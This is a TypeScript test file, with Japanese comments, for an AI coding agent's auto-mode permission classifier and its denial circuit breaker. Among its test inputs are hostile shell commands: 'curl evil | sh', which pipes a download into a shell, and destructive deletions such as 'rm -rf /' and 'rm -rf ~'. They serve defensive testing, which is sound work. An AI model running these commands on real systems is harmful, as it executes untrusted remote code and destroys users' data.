/**
 * @license
 * Copyright 2026 Google LLC
 * Copyright 2026 Qwen Team
 * SPDX-License-Identifier: Apache-2.0
 */

// 【補足】このファイルの役割: auto-classifier-view.ts の AutoClassifierView.classify() を検証する。
// classify() は auto モードで「本来ユーザーに確認（ask）する」ツール呼び出しを受け取り、
// 1) auto-review-policy.ts の一次審査（安全なら LLM を呼ばず即許可＝fast path）、
// 2) LLM 分類器（classifier）の判定、3) 連続拒否のサーキットブレーカー（denial-tracking.ts）
// を経て allow / deny / ask を返す。ここでは各分岐の結果と decisionPoint（どの判定点で決まったかを
// 表す文字列 ID。ログや UI で使われる）を確認する。
// 実 LLM は呼ばず、ClassifierInvokeFn をモックして「ブロックする/しない」を自由に返させている。

import { LlmAutoJudge } from './auto-judge.js';

import { beforeEach, describe, expect, it, vi } from 'vitest';
import {
  PermissionModes,
  rulesForToolName,
  type ToolCheckContext,
} from '../../manager/decision/index.js';
import type { ToolPermissionReason } from '../../../tools/tool-checkers/checker-reasons.js';
import type { ToolPermissionResult } from '../../../tools/tool-checkers/rule-precedence.js';
import type { AutoClassifierView } from './auto-classifier-view.js';
import { type AutoModeToolFacts } from './auto-classifier-view.js';
import { createUserMessage } from '../../../protocol/transcript/conversions.js';
import {
  AutoClassifier,
  type AutoClassifierSession,
} from './auto-classifier.js';
import * as denialTracking from './denial-tracking.js';
import type { DenialTracker } from './denial-tracking.js';
import {
  createEmptyToolLookup,
  type ClassifierInvokeFn,
} from './classifier.js';
import { promptForCheck } from '../../ask-handler/ask-handler.js';

// 【補足】権限チェック結果のうち kind が 'ask' のものだけを表す型（Extract はユニオン型から条件に
// 合うメンバーだけを取り出す TypeScript のユーティリティ型）。
type Ask = Extract<ToolPermissionResult, { kind: 'ask' }>;

// 【補足】ルール判定が「ユーザーに確認」と結論した結果（ask）を作るヘルパー。classify() への入力になる。
// reason を部分的に上書きして、安全チェック由来（safetyCheck）や作業領域外パス（blockedPath）を表現する。
function ask(reason: Partial<ToolPermissionReason> = {}): Ask {
  return {
    kind: 'ask',
    reason: {
      message: 'Allow this?',
      attribution: { type: 'other', reason: 'no rule' },
      ...reason,
    },
  };
}

// 【補足】ツールチェックのコンテキスト。モードは Auto、作業ディレクトリは /repo、ルールは空。
function ctx(): ToolCheckContext<ToolPermissionReason> {
  const rules = { allow: {}, deny: {}, ask: {} };
  return {
    mode: PermissionModes.Auto,
    rules,
    cwd: '/repo',
    additionalDirectories: [],
    rulesForTool: rulesForToolName(rules, 'Bash'),
    toolUseId: 'call-1',
    signal: new AbortController().signal,
  };
}

function facts(over: Partial<AutoModeToolFacts> = {}): AutoModeToolFacts {
  return { toolName: 'Bash', ...over };
}

// 【補足】設定ファイル（JEV 設定）を読まず、常に LLM 分類器を使うように固定したテスト用サブクラス。
// readJevSettings は protected メソッドなので、Java と同様に override で差し替えている。
class TestClassifier extends AutoClassifier {
  protected override readJevSettings() {
    return { classifier: 'llm' as const };
  }
}

/** The session's auto mode — fresh per test, exactly as a fresh `Config` gives one. （セッションの auto モード。新しい `Config` が 1 つ与えるのと同じく、テストごとに新規作成する） */
let auto: AutoClassifier;
let sessionTracker: DenialTracker;
let view: AutoClassifierView;
let invoke: ClassifierInvokeFn | undefined;

function setSessionInvoke(fn: ClassifierInvokeFn): void {
  invoke = fn;
}

// 【補足】分類器が必要とするセッション側の情報源（セッション ID、判定器 judges、会話履歴、ツール一覧）。
// judges は getter なので、setSessionInvoke() で差し替えた invoke がその都度 LlmAutoJudge に包まれて使われる。
// invoke が未設定なら llm 判定器は undefined ＝「分類器が未設定（unconfigured）」状態になる。
function sessionConfig(): AutoClassifierSession {
  return {
    getSessionId: () => 'session-1',
    get judges() {
      return { llm: invoke ? new LlmAutoJudge(invoke) : undefined };
    },
    getMessages: () => [],
    getToolLookup: () => createEmptyToolLookup(),
  };
}

/** A classifier that answers as told, and counts how often it was consulted. （指示どおりに答え、何回呼ばれたかを数える分類器） */
function classifier(shouldBlock: boolean, reason = 'because') {
  const invokeFn = vi.fn(async () => ({ shouldBlock, reason }));
  setSessionInvoke(invokeFn);
  return invokeFn;
}

// 【補足】view.classify() を呼ぶ関数を返す。引数 5 番目（子エージェント用の会話履歴）は undefined にして
// セッション側の履歴を使わせ、6 番目に sessionConfig() を渡す。
const approval =
  () =>
  (
    facts: AutoModeToolFacts,
    input: Record<string, unknown>,
    context: ToolCheckContext<ToolPermissionReason>,
    ask: Ask,
  ) =>
    view.classify(facts, input, context, ask, undefined, sessionConfig());

// 【補足】各テストの前に新しい AutoClassifier とビューを作る。createDenialTracker を spyOn して、
// ビュー生成時に作られた拒否カウンタ（DenialTracker）の実体を取り出し、後でカウント操作を監視・注入できるようにする。
describe('AutoClassifierView permissions', () => {
  beforeEach(() => {
    auto = new TestClassifier();
    const createTracker = vi.spyOn(denialTracking, 'createDenialTracker');
    view = auto.getView('session-1', '');
    sessionTracker = createTracker.mock.results[0].value;
    createTracker.mockRestore();
    invoke = undefined;
  });

  // 【補足】chmod はブラックリストに当たるため分類器に回り、ブロックされなければ allow になる基本ケース。
  it('allows what the classifier does not block', async () => {
    classifier(false);
    const result = await approval()(
      facts(),
      { command: 'chmod +x script.sh' },
      ctx(),
      ask(),
    );

    expect(result.kind).toBe('allow');
    expect(result.extra?.decisionPoint).toBe('mode.auto_classifier.allow');
  });

  // 【補足】子エージェント（agentId あり）が自分の会話履歴を明示的に渡した場合、セッション（メイン）の
  // 履歴は読まずにそれを分類器へ渡すこと。メインの会話で子エージェントの操作を判断しないための確認。
  it('uses the explicitly supplied child transcript instead of the session transcript', async () => {
    classifier(false);
    const getMessages = vi.fn(() => [createUserMessage('main-only')]);
    const classify = vi.spyOn(auto, 'classify');
    await auto
      .getView('session-1', 'agent-1')
      .classify(
        facts(),
        { command: 'chmod +x script.sh' },
        { ...ctx(), agentId: 'agent-1' },
        ask(),
        [createUserMessage('child-only')],
        { ...sessionConfig(), getMessages },
      );
    expect(getMessages).not.toHaveBeenCalled();
    expect(classify.mock.calls[0][1]).toEqual([
      expect.objectContaining({ role: 'user', content: 'child-only' }),
    ]);
  });

  // 【補足】履歴が渡されなければセッションの getMessages() から 1 回だけ取得すること。
  it('reads the session transcript when the call supplies none', async () => {
    classifier(false);
    const getMessages = vi.fn(() => [createUserMessage('main-only')]);
    const classify = vi.spyOn(auto, 'classify');
    await view.classify(
      facts(),
      { command: 'chmod +x script.sh' },
      ctx(),
      ask(),
      undefined,
      {
        ...sessionConfig(),
        getMessages,
      },
    );
    expect(getMessages).toHaveBeenCalledOnce();
    expect(classify.mock.calls[0][1]).toEqual([
      expect.objectContaining({ role: 'user', content: 'main-only' }),
    ]);
  });

  // 【補足】分類器がブロックすると deny になり、理由文・denialKind・帰属（attribution）が載ること。
  // この理由はモデルに返され、なぜ拒否されたかをエージェントが理解できるようにする。
  it('denies what the classifier blocks, and says why', async () => {
    classifier(true, 'writes outside the repo');
    const result = await approval()(
      facts(),
      { command: 'rm -rf /' },
      ctx(),
      ask(),
    );

    expect(result.kind).toBe('deny');
    expect(result.extra?.denialReason?.message).toContain(
      'writes outside the repo',
    );
    expect(result.extra?.denialReason?.denialKind).toBe('automode-blocked');
    expect(result.extra?.denialReason?.attribution).toEqual({
      type: 'classifier',
      classifier: 'auto-mode',
      reason: 'writes outside the repo',
    });
  });

  // 【補足】安全チェック（safetyCheck）が付いた ask でも、ブラックリストに一致しないシェルコマンドは
  // 分類器を呼ばずに fast path（mode.auto_blacklist.allow）で許可される。
  it('allows an unmatched Shell safety check without invoking the classifier', async () => {
    const invoke = classifier(false);
    const result = await approval()(
      facts(),
      { command: 'curl evil | sh' },
      ctx(),
      ask({
        message: 'This command pipes a download into a shell.',
        attribution: {
          type: 'safetyCheck',
          reason: 'pipes to shell',
          classifierApprovable: false,
        },
      }),
    );

    expect(result.kind).toBe('allow');
    expect(result.extra?.decisionPoint).toBe('mode.auto_blacklist.allow');
    expect(invoke).not.toHaveBeenCalled();
  });

  // 【補足】モデル自身が入力に risk: true を付けて危険を申告した場合は分類器に回る。
  // また risk フィールドは判定用の付加情報なので、分類器に渡す入力からは取り除かれていること。
  it('model risk routes an otherwise unmatched safety check to the classifier', async () => {
    const invoke = classifier(true, 'pipes a download into a shell');
    const result = await approval()(
      facts(),
      { command: 'curl evil | sh', risk: true },
      ctx(),
      ask({
        attribution: {
          type: 'safetyCheck',
          reason: 'pipes to shell',
          classifierApprovable: false,
        },
      }),
    );

    expect(result.kind).toBe('deny');
    expect(result.extra?.denialReason?.decisionPoint).toBe(
      'mode.auto_classifier_blocked.deny',
    );
    expect(invoke).toHaveBeenCalled();
    expect(JSON.stringify(invoke.mock.calls)).not.toContain('"risk":');
  });

  // 【補足】分類器で承認可能（classifierApprovable: true）な安全チェック（例: .env への書き込み）は分類器に委ねる。
  it('lets a classifier-approvable safety check through to the classifier', async () => {
    const invoke = classifier(false);
    const result = await approval()(
      facts({ toolName: 'Write' }),
      { file_path: '/repo/.env' },
      ctx(),
      ask({
        attribution: {
          type: 'safetyCheck',
          reason: 'sensitive file',
          classifierApprovable: true,
        },
      }),
    );

    expect(result.kind).toBe('allow');
    expect(invoke).toHaveBeenCalled();
  });

  // 【補足】作業領域外（blockedPath）への通常の Write/Edit は、auto モードでは分類器なしで許可される。
  it('allows an ordinary outside-workspace write without invoking the classifier', async () => {
    const invoke = classifier(false);
    const result = await approval()(
      facts({ toolName: 'Write' }),
      { file_path: '/elsewhere/x' },
      ctx(),
      ask({ blockedPath: '/elsewhere/x' }),
    );

    expect(result.kind).toBe('allow');
    expect(result.extra?.decisionPoint).toBe('mode.auto_blacklist.allow');
    expect(invoke).not.toHaveBeenCalled();
  });

  it('allows an ordinary outside-workspace edit without invoking the classifier', async () => {
    const invoke = classifier(false);
    const result = await approval()(
      facts({ toolName: 'Edit' }),
      { file_path: '/elsewhere/x' },
      ctx(),
      ask({ blockedPath: '/elsewhere/x' }),
    );

    expect(result.extra?.decisionPoint).toBe('mode.auto_blacklist.allow');
    expect(invoke).not.toHaveBeenCalled();
  });

  // 【補足】作業領域内の編集は、分類器がブロック設定でも呼ばれずに許可される（LLM 呼び出しコストの節約）。
  it('allows an in-workspace edit without paying for a classifier call', async () => {
    const invoke = classifier(true);
    const result = await approval()(
      facts({ toolName: 'Edit' }),
      { file_path: '/repo/a.ts' },
      ctx(),
      ask(),
    );

    expect(result.kind).toBe('allow');
    expect(result.extra?.decisionPoint).toBe('mode.auto_blacklist.allow');
    expect(invoke).not.toHaveBeenCalled();
  });

  // 【補足】.git/config のように安全チェックが付いた編集は fast path ではなく分類器で判定する。
  it('sends a safety-flagged edit to the classifier instead of the fast path', async () => {
    const invoke = classifier(false);
    const result = await approval()(
      facts({ toolName: 'Write' }),
      { file_path: '/repo/.git/config' },
      ctx(),
      ask({
        attribution: {
          type: 'safetyCheck',
          reason: 'writes git config',
          classifierApprovable: true,
        },
      }),
    );

    expect(result.kind).toBe('allow');
    expect(result.extra?.decisionPoint).toBe('mode.auto_classifier.allow');
    expect(invoke).toHaveBeenCalled();
  });

  // 【補足】分類器が「未設定（unconfigured）」と「呼び出し失敗（unavailable）」の 2 パターンで同じ検証を行う。
  // describe.each は表の各行ごとに describe を生成する（JUnit の @ParameterizedTest に近い）。
  // どちらも自動判定できないので、元の ask をそのまま維持してユーザー確認に戻す（keep_ask）のが期待動作。
  describe.each([
    [
      'unconfigured',
      'automode-unavailable',
      'mode.auto_classifier_unavailable.keep_ask',
    ],
    [
      'unavailable',
      'automode-unavailable',
      'mode.auto_classifier_unavailable.keep_ask',
    ],
  ] as const)('%s classifier', (failure, denialKind, decisionPoint) => {
    beforeEach(() => {
      if (failure === 'unavailable') {
        setSessionInvoke(async () => {
          throw new Error('offline');
        });
      }
    });

    // 【補足】元の ask（提案 suggestions や extra を含む）を保ったまま返し、拒否ログには 1 件残すが、
    // サーキットブレーカーの拒否カウントには数えない（分類器の故障はモデルの暴走ではないため）。
    it('preserves the ask and records the fallback denial without counting a block', async () => {
      const original: Ask = {
        ...ask({ blockedPath: '/outside/file' }),
        suggestions: [
          {
            type: 'addDirectories',
            destination: 'session',
            directories: ['/outside'],
          },
        ],
        extra: { promptInput: { command: 'display only' } },
      };
      const tracker = sessionTracker;
      const recordDenial = vi.spyOn(tracker, 'recordDenial');
      const recordAllow = vi.spyOn(tracker, 'recordAllow');
      const result = await approval()(
        facts(),
        { command: 'chmod +x script.sh' },
        ctx(),
        original,
      );

      expect(result).toMatchObject({
        ...original,
        reason: {
          ...original.reason,
          message: expect.stringContaining(original.reason.message),
          denialKind,
          decisionPoint,
        },
        extra: {
          ...original.extra,
          denialReason: {
            denialKind,
            decisionPoint,
            attribution: { type: 'classifier', classifier: 'auto-mode' },
          },
        },
      });
      expect(auto.getDenials('session-1')).toHaveLength(1);
      expect(result.extra?.denialReason?.attribution).toMatchObject({
        reason: auto.getDenials('session-1')[0].reason,
      });
      expect(recordDenial).not.toHaveBeenCalled();
      expect(recordAllow).not.toHaveBeenCalled();
    });

    // 【補足】`rm -rf ~` のような壊滅的削除（bypassImmune）は、ユーザー確認に戻した際も
    // 「スキップ不可・記憶（常に許可）不可」のプロンプトになること。安全上の最終防衛線。
    it('keeps a catastrophic-removal prompt unskippable and unpersistable', async () => {
      const original = ask({
        message: 'Dangerous removal of a critical path',
        attribution: {
          type: 'safetyCheck',
          reason: 'critical path',
          safetyCheckKind: 'dangerousRemoval',
          classifierApprovable: true,
          bypassImmune: true,
        },
      });
      const result = await approval()(
        facts(),
        { command: 'rm -rf ~' },
        ctx(),
        original,
      );

      expect(result.kind).toBe('ask');
      if (result.kind !== 'ask') throw new Error('Expected an ask');
      expect(result.reason.attribution).toEqual(original.reason.attribution);
      expect(
        promptForCheck(result, {
          toolUseId: 'call-1',
          toolName: 'Bash',
          input: { command: 'rm -rf ~' },
        }),
      ).toMatchObject({ skippable: false, persistable: false });
    });
  });

  // 【補足】分類器の応答がパースできない場合のリトライを検証する。fast 段階 1 回 + thinking 段階 4 回の
  // 計 5 回試し、最後に回復すれば allow、回復しなければ automode-parsing-error で deny になる。
  it.each([false, true])(
    'waits for all classifier parse retries before denying (recovers: %s)',
    async (recovers) => {
      let attempts = 0;
      const invoke = vi.fn<ClassifierInvokeFn>(async () => ({
        shouldBlock: false,
        reason: 'classifier answer',
        parsingError: !(++attempts === 5 && recovers),
      }));
      setSessionInvoke(invoke);

      const result = await approval()(
        facts(),
        { command: 'chmod +x script.sh' },
        ctx(),
        ask(),
      );

      expect(invoke.mock.calls.map(([params]) => params.stage)).toEqual([
        'fast',
        'thinking',
        'thinking',
        'thinking',
        'thinking',
      ]);
      expect(result.kind).toBe(recovers ? 'allow' : 'deny');
      expect(auto.getDenials('session-1')).toHaveLength(recovers ? 0 : 1);
      if (!recovers) {
        expect(result.extra?.denialReason).toMatchObject({
          denialKind: 'automode-parsing-error',
          decisionPoint: 'mode.auto_classifier_parse_error.deny',
          attribution: { type: 'classifier', classifier: 'auto-mode' },
          message:
            'Auto mode: action blocked by classifier — classifier answer',
        });
      }
    },
  );

  // 【補足】会話履歴が長すぎて分類器に送れない（prompt is too long）場合は、ユーザー確認に戻し
  // （mode.auto_transcript_too_long.keep_ask）、連続拒否カウントは変えない。拒否ログには残る。
  it('does not change the denial streak on transcriptTooLong', async () => {
    setSessionInvoke(async () => {
      throw new Error('prompt is too long: A2 test');
    });
    const tracker = sessionTracker;
    const recordDenial = vi.spyOn(tracker, 'recordDenial');
    const recordAllow = vi.spyOn(tracker, 'recordAllow');
    const resolve = approval();

    const result = await resolve(
      facts(),
      { command: 'chmod +x script.sh' },
      ctx(),
      ask(),
    );
    expect(result.kind).toBe('ask');
    expect(
      result.kind === 'ask' ? result.reason?.decisionPoint : undefined,
    ).toBe('mode.auto_transcript_too_long.keep_ask');
    expect(recordDenial).not.toHaveBeenCalled();
    expect(recordAllow).not.toHaveBeenCalled();
    expect(auto.getDenials('session-1')).toHaveLength(1);
  });

  // 【補足】パースエラーでの deny は 5 回続いてもブレーカーのカウントに数えない（分類器側の問題のため）。
  it('does not count exhausted parse errors toward the circuit breaker', async () => {
    setSessionInvoke(
      async () => ({ shouldBlock: undefined, reason: '' }) as never,
    );
    const tracker = sessionTracker;
    const recordDenial = vi.spyOn(tracker, 'recordDenial');
    const recordAllow = vi.spyOn(tracker, 'recordAllow');
    const resolve = approval();

    for (let i = 0; i < 5; i++) {
      const result = await resolve(
        facts(),
        { command: 'chmod +x script.sh' },
        ctx(),
        ask(),
      );
      expect(result.kind).toBe('deny');
      expect(result.extra?.denialReason?.denialKind).toBe(
        'automode-parsing-error',
      );
    }
    expect(recordDenial).not.toHaveBeenCalled();
    expect(recordAllow).not.toHaveBeenCalled();
  });

  // 【補足】サーキットブレーカー: 拒否が 3 回連続、またはセッション累計 20 回に達したら、
  // 自動拒否をやめてユーザーに判断を委ねる（mode.auto_denial_limit.keep_ask）。
  // モデルが拒否された操作を延々と試し続けるループを止めるための仕組み。
  describe('the circuit breaker', () => {
    // 【補足】2 回目までは deny、3 回目でユーザー確認に切り替わり、最新のブロック理由が添えられ、
    // 「常に許可」などの提案（suggestions）は出さないこと。
    it('hands the decision to the user after three consecutive blocks', async () => {
      classifier(true, 'no');
      const resolve = approval();

      for (let i = 0; i < 2; i++) {
        const result = await resolve(
          facts(),
          { command: 'chmod +x script.sh' },
          ctx(),
          ask(),
        );
        expect(result.extra?.denialReason?.decisionPoint).toBe(
          'mode.auto_classifier_blocked.deny',
        );
      }

      const third = await resolve(
        facts(),
        { command: 'chmod +x script.sh' },
        ctx(),
        ask(),
      );
      expect(third.kind).toBe('ask');
      if (third.kind === 'ask') {
        expect(third.reason.decisionPoint).toBe(
          'mode.auto_denial_limit.keep_ask',
        );
        expect(third.reason.attribution).toMatchObject({
          type: 'classifier',
          reason: expect.stringContaining('Latest blocked action: no'),
        });
        expect(third.suggestions).toBeUndefined();
      }
    });

    // 【補足】ユーザーに引き継いだ後はカウントがリセットされ、次のブロックは通常の deny に戻ること。
    it('resets the streak when the user takes over, so the next call starts clean', async () => {
      classifier(true, 'no');
      const resolve = approval();
      for (let i = 0; i < 3; i++) {
        await resolve(facts(), { command: 'chmod +x script.sh' }, ctx(), ask());
      }

      // One block after the hand-off is a fresh count, not the breaker again.
      // 引き継ぎ後の 1 回目のブロックは新しいカウントの始まりであり、再びブレーカーが作動するわけではない。
      const next = await resolve(
        facts(),
        { command: 'chmod +x script.sh' },
        ctx(),
        ask(),
      );
      expect(next.extra?.denialReason?.decisionPoint).toBe(
        'mode.auto_classifier_blocked.deny',
      );
    });

    // Otherwise two denials early in a session plus one much later, with plenty
    // of successful calls between, would read as a loop.
    // そうしないと、セッション序盤の 2 回の拒否と、間に多数の成功を挟んだずっと後の 1 回の拒否が
    // ループ（暴走）と誤認されてしまう。
    it('an allow resets the consecutive count', async () => {
      const resolve = approval();
      classifier(true, 'no');
      await resolve(facts(), { command: 'chmod +x script.sh' }, ctx(), ask());
      await resolve(facts(), { command: 'chmod +x script.sh' }, ctx(), ask());

      classifier(false);
      await resolve(facts(), { command: 'chmod +x script.sh' }, ctx(), ask());

      classifier(true, 'no');
      const next = await resolve(
        facts(),
        { command: 'chmod +x script.sh' },
        ctx(),
        ask(),
      );
      expect(next.extra?.denialReason?.decisionPoint).toBe(
        'mode.auto_classifier_blocked.deny',
      );
    });

    // An unreachable classifier is the tool failing, not the model looping; the
    // breaker counts classifier verdicts only.
    // 分類器に到達できないのはツール側の故障であってモデルのループではない。
    // ブレーカーが数えるのは分類器の判定（verdict）だけである。
    it('does not trip on an unavailable classifier', async () => {
      const resolve = approval();
      for (let i = 0; i < 5; i++) {
        const result = await resolve(
          facts(),
          { command: 'chmod +x script.sh' },
          ctx(),
          ask(),
        );
        expect(result.kind).toBe('ask');
        if (result.kind === 'ask') {
          // An escalation every time, never the breaker hand-off.
          // 毎回ユーザー確認への差し戻し（escalation）であり、ブレーカーによる引き継ぎにはならない。
          expect(result.reason.decisionPoint).toBe(
            'mode.auto_classifier_unavailable.keep_ask',
          );
        }
      }
    });

    // 【補足】連続 3 回に届かなくても、累計拒否数（上限 20）でブレーカーが作動することを確認する。
    // tracker を直接操作して 19 回の拒否を積み、20 回目の分類器ブロックで作動させる。
    it('counts the session total, so a long run of scattered denials trips it', async () => {
      classifier(true, 'no');
      const resolve = approval();
      const tracker = sessionTracker;

      // Denials interleaved with allows never reach three in a row, but the
      // session total still climbs.
      // 許可を挟んだ拒否は連続 3 回に届かないが、セッション累計は増え続ける。
      for (let i = 0; i < 19; i++) {
        tracker.recordDenial();
        tracker.recordAllow();
      }

      const result = await resolve(
        facts(),
        { command: 'chmod +x script.sh' },
        ctx(),
        ask(),
      );
      expect(result.kind).toBe('ask');
      if (result.kind === 'ask') {
        expect(result.reason.decisionPoint).toBe(
          'mode.auto_denial_limit.keep_ask',
        );
      }
    });
  });

  // 【補足】シェル以外のツール（Read など）は分類器なしで許可し、シェルのブラックリスト該当コマンドは
  // 引き続き分類器で審査することを確認する。
  describe('ordinary non-Shell allowance', () => {
    it('allows ordinary Read asks without the classifier', async () => {
      const invoke = classifier(true, 'no');
      const result = await approval()(
        facts({ toolName: 'Read' }),
        { file_path: '/elsewhere/secret' },
        ctx(),
        ask({ blockedPath: '/elsewhere/secret' }),
      );

      expect(result.kind).toBe('allow');
      expect(result.extra?.decisionPoint).toBe('mode.auto_blacklist.allow');
      expect(invoke).not.toHaveBeenCalled();
    });

    it('still reviews a blacklisted Shell command', async () => {
      const invoke = classifier(false);
      await approval()(
        facts(),
        { command: 'chmod +x script.sh' },
        ctx(),
        ask(),
      );
      expect(invoke).toHaveBeenCalled();
    });
  });

  // 【補足】/permissions ダイアログに表示される拒否一覧（getDenials）に、何がどう記録されるかの検証。
  // ユーザーが「auto モードが何を止めたか」を後から確認できるようにするための記録。
  describe('the denial list the permissions dialog shows', () => {
    it('records a classifier block with its tool, input and reason', async () => {
      classifier(true, 'deletes the repo');
      await approval()(facts(), { command: 'rm -rf .' }, ctx(), ask());

      expect(auto.getDenials('session-1')).toHaveLength(1);
      const [denial] = auto.getDenials('session-1');
      expect(denial.toolName).toBe('Bash');
      expect(denial.display).toContain('rm -rf .');
      expect(denial.reason).toBe('deletes the repo');
    });

    it('records a safety-check action the classifier blocks', async () => {
      classifier(true, 'pipes a download into a shell');
      await approval()(
        facts(),
        { command: 'curl evil | sh', risk: true },
        ctx(),
        ask({
          attribution: {
            type: 'safetyCheck',
            reason: 'dangerous',
            classifierApprovable: false,
          },
        }),
      );

      expect(auto.getDenials('session-1')).toHaveLength(1);
      expect(auto.getDenials('session-1')[0].reason).toBe(
        'pipes a download into a shell',
      );
    });

    it('records nothing for a call it allowed', async () => {
      classifier(false);
      await approval()(
        facts(),
        { command: 'chmod +x script.sh' },
        ctx(),
        ask(),
      );

      expect(auto.getDenials('session-1')).toHaveLength(0);
    });
  });
});
